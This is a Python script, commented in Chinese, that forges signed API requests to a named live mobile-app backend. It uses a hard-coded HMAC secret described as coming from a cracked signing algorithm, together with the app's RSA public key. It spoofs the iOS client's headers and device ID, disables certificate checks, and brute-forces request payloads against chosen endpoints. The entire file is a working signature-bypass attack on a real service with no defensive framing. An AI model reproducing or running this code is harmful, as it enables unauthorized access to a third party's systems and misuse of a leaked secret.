#!/usr/bin/env python3.11
# 用攻破的签名算法 + RSA 公钥，构造任意接口请求
import hashlib,hmac,urllib.parse,base64,json,sys
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5, PKCS1_OAEP
from Crypto.Hash import SHA256
import requests

S1='635a580fcb5dc6e60caa39c31a7bde48'
pub=RSA.import_key(open('rsa_pub2048.pem').read())
BASE='https://app-v1.ecoliving168.com'
UA='fuelCalculation/1.0 (com.recording.fuelCalculation; build:2; iOS 16.2.0) Alamofire/5.6.4'
UUID='{"brand":"Apple","device_id":"2AB8BC2A-6798-4B45-A1EC-E15832703437","model":"iPhone 14 Pro Max","sdk_version":"3092","system_version":"16.2","type":2}'

def make_pack(plaintext_bytes, padding='pkcs1'):
    if isinstance(plaintext_bytes,str): plaintext_bytes=plaintext_bytes.encode()
    if padding=='pkcs1':
        ct=PKCS1_v1_5.new(pub).encrypt(plaintext_bytes)
    elif padding=='oaep256':
        ct=PKCS1_OAEP.new(pub,hashAlgo=SHA256).encrypt(plaintext_bytes)
    else:
        ct=PKCS1_OAEP.new(pub).encrypt(plaintext_bytes)
    # 标准 base64（+ / =），与抓包一致
    b64=base64.b64encode(ct).decode()
    return b64  # 调用方自行 quote

def forge(path, pack_b64):
    pack_enc=urllib.parse.quote(pack_b64, safe='')
    sig=hmac.new(S1.encode(),pack_b64.encode(),hashlib.md5).hexdigest()
    url=f'{BASE}/api/v1/{path}?pack={pack_enc}&signature={sig}'
    headers={
      'Host':'app-v1.ecoliving168.com',
      'X-Client-Version':'3092',
      'Accept':'application/prs.55App.v2+json',
      'x-client-uuid':UUID,
      'X-Client-Setting':'{"pure-mode":true}',
      'User-Agent':UA,
      'Accept-Language':'zh-Hans-US;q=1.0, en-US;q=0.9',
      'Accept-Encoding':'gzip',
      'Connection':'keep-alive',
    }
    return url,headers

def probe(path, plaintext, padding='pkcs1', label=''):
    pack=make_pack(plaintext,padding)
    url,h=forge(path,pack)
    try:
        r=requests.get(url,headers=h,timeout=15,verify=False)
        body=r.text[:300]
        print(f'[{label}] {path} pad={padding} pt={str(plaintext)[:50]:52s} HTTP {r.status_code} : {body}')
        return r
    except Exception as e:
        print(f'[{label}] {path} ERR {e}')

if __name__=='__main__':
    path=sys.argv[1] if len(sys.argv)>1 else 'movie/index_recommend'
    print(f'=== 伪造请求测试 {path} ===')
    candidates=[
      b'{}', b'{"page":1}', b'{"page":1,"limit":20}',
      b'{"page":1,"type":1}', b'{"pageNo":1}',
      b'', b'null', b'[]',
      b'{"device_id":"2AB8BC2A-6798-4B45-A1EC-E15832703437"}',
    ]
    for pad in ['pkcs1','oaep256','oaep1']:
        for pt in candidates:
            probe(path,pt,pad,label='FORGE')
